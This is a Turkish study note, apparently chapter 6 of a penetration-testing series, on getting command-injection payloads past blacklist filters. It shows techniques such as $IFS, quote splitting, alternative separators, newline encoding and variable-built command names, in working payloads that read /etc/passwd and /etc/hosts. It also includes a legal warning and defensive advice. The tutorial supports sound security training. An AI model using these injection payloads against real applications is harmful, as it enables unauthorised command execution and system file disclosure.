---
title: "Bölüm 6 - Command Injection Filtre Atlatma Teknikleri"
ana-not: "[[00_Command_Injection_İndeks]]"
tarih: 2026-12-26
aliases:
  - Command Injection Filtre Atlatma
  - Command Injection Bypass
  - IFS
tags:
  - siber-guvenlik
  - web
  - command-injection
  - filtre-atlatma
---

# Bölüm 6 - Command Injection Filtre Atlatma Teknikleri

> 📚 [İndeks](00_Command_Injection_%C4%B0ndeks.md) · ⬅️ [Bölüm 5](05_Command_Injection_Reverse_Shell.md)

> [!WARNING]
> **Yasal uyarı**
> Bu teknikleri yalnızca kendi lab ortamında veya izinli hedeflerde dene.

Command Injection zafiyeti bulunan uygulamalarda her zaman istenen komutların çalıştırılması ya da zafiyeti sömürmek, tespit etmek mümkün olmayabilir. Uygulama geliştiriciler filtreleme ve doğrulama yöntemleriyle bu tür saldırıları engellemeye çalışırken, saldırganlar çeşitli bypass tekniklerini kullanarak bu filtreleri atlatabilirler. Bu bölümde bu teknikler ele alınacaktır.

## 1. Whitespace Karakterlerini Kaldırmak
Bazı filtreler, komutların arasındaki boşluk karakterlerini engelleyebilir. Bu durumda, alternatif karakterler veya yöntemler kullanarak komutlar çalıştırılabilir.

* **Filtre:** Boşluk karakteri engelli.
* **Bypass Yöntemi:** `$IFS` kullanarak:

```bash
ls${IFS}/etc/passwd
```

## 2. Tek ve Çift Tırnak Kullanımı
Filtrelerin belirli kelimeleri veya komutları engellediği durumlarda, tek ve çift tırnak kullanarak bu kelimeler atlatılabilir.

* **Filtre:** `whoami` kelimesi engelli.
* **Bypass Yöntemi:** Tek tırnak kullanarak:

```bash
w'h'o'am'i
```

* **Bypass Yöntemi:** Çift tırnak kullanarak:

```bash
w"h"o"am"i
```

* **Bypass Yöntemi:** Backticks kullanarak:

```bash
wh``oami
```

## 3. $() ve Backticks Kullanımı
Alt komutlar çalıştırmak için `$()` veya `` ` ` `` kullanılabilir. Komut adının arasına boş ya da kelime üreten bir alt komut eklenerek kelime bölünür; kabuk bunu yine aynı komut olarak çalıştırır, kelime filtresi ise eşleşme bulamaz.

* **Filtre:** `whoami` kelimesi engelli.
* **Bypass Yöntemi:** `$()` kullanarak:

```bash
who$()ami
```

* **Bypass Yöntemi:** Backticks kullanarak:

```bash
who`echo am`i
```

## 4. Çoklu Komut Dizilimi
Birden fazla komut kullanarak filtrelerin atlatılması sağlanabilir. Bir komut dizisinde, filtrelenmeyen bir karakter kullanılarak diğer komut çalıştırılabilir.

* **Filtre:** `&&` siliniyor (`google.com && cat /etc/passwd` → `google.com cat /etc/passwd`).
* **Bypass Yöntemi:** `;` kullanarak:

```bash
google.com ; cat /etc/passwd
```

* **Filtre:** `;` siliniyor (`; cat /etc/passwd` → `cat /etc/passwd`).
* **Bypass Yöntemi:** `||` kullanarak:

```bash
|| cat /etc/passwd
```

## 5. Teknikleri Birleştirmek
Gerçek uygulamalarda filtreler çoğu zaman tek bir şeyi değil, birkaç karakteri ve kelimeyi birlikte engeller (kara liste). Böyle durumlarda yukarıdaki teknikler aynı payload içinde birlikte kullanılır. Hangi parçanın engellendiğini anlamak için önce tek tek deneyin: önce komut ayırıcıyı, sonra komut adını, en son boşluğu.

* **Filtre:** `&`, `|`, boşluk ve `ls` engelli.
* **Bypass Yöntemi:** Ayırıcı için `;`, komut adı için tırnak, boşluk için `${IFS}`:

```bash
google.com;l"s"${IFS}-la
```

* **Filtre:** Boşluk, `head` ve `etc` engelli.
* **Bypass Yöntemi:** Hem komut adı hem dosya yolu tırnakla bölünür, boşluklar `${IFS}` olur:

```bash
google.com;h'e'ad${IFS}-n${IFS}3${IFS}/e't'c/hosts
```

* **Filtre:** `;`, `&`, `|` engelli, komut ayırıcı kalmamış.
* **Bypass Yöntemi:** Yeni satır karakteri de komutları ayırır. İstekte `%0a` olarak gönderilir. Form alanına yazıldığında tarayıcı `%` işaretini kodlar (`%250a`); bu yüzden isteğin Burp Suite gibi bir araçla düzenlenmesi gerekir:

```
google.com%0aw"h"o"am"i
```

* **Filtre:** Komut adları engelli, tırnak da süzülüyor.
* **Bypass Yöntemi:** Komut adı değişkenlerle parça parça kurulur:

```bash
google.com;a=wh;b=oami;$a$b
```

> [!TIP]
> **Ek not (kaynak metne ait değil)**
> - **`$IFS` nedir:** Kabuğun kelimeleri ayırmak için kullandığı değişkendir, varsayılan değeri boşluk, sekme ve yeni satırdır. `${IFS}` şeklinde süslü parantezle yazmak, arkasından gelen harflerin değişken adına karışmasını önler.
> - **Geçerli olduğu yer:** Bu teknikler Linux kabukları içindir, Windows cmd'de çalışmaz.
> - **Savunma tarafı:** Bu bölüm kara listenin neden yetmediğini gösterir. Engellenen kelime ve karakterler hep başka şekilde yazılabilir. Çözüm girdiyi shell'e göndermemek, göndermek gerekiyorsa `escapeshellarg()` ve beyaz liste kullanmaktır: [Bölüm 3](03_Result-based_Command_Injection.md).

---
> 📚 [İndeks](00_Command_Injection_%C4%B0ndeks.md) · ⬅️ [Bölüm 5](05_Command_Injection_Reverse_Shell.md) · ➡️ [Bölüm 7](07_Command_Injection_Tarama_Ara%C3%A7lar%C4%B1.md)
